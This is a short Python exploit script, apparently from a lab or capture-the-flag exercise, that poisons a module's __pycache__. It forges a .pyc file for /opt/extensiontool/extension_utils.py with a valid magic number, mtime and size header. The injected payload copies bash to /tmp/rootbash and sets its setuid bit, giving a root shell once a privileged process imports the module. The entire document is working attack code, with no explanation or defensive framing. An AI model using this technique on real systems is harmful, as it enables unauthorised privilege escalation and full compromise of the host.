import os
import marshal
import importlib.util
import struct

alvo_source = '/opt/extensiontool/extension_utils.py'
cache_dir = '/opt/extensiontool/__pycache__/'

pyc_fake = cache_dir + 'extension_utils.cpython-312.pyc'

payload = 'import os; os.system("cp /usr/bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")'

stat = os.stat(alvo_source)
mtime = int(stat.st_mtime)
size = stat.st_size & 0xFFFFFFFF
magic_number = importlib.util.MAGIC_NUMBER

code_obj = compile(payload, alvo_source, 'exec')
bytecode = marshal.dumps(code_obj)


header = magic_number + struct.pack('<II', 0, mtime) + struct.pack('<I', size)

with open(pyc_fake, 'wb') as f:
    f.write(header)
    f.write(bytecode)

print(f"[+] Malicious file created: {pyc_fake}")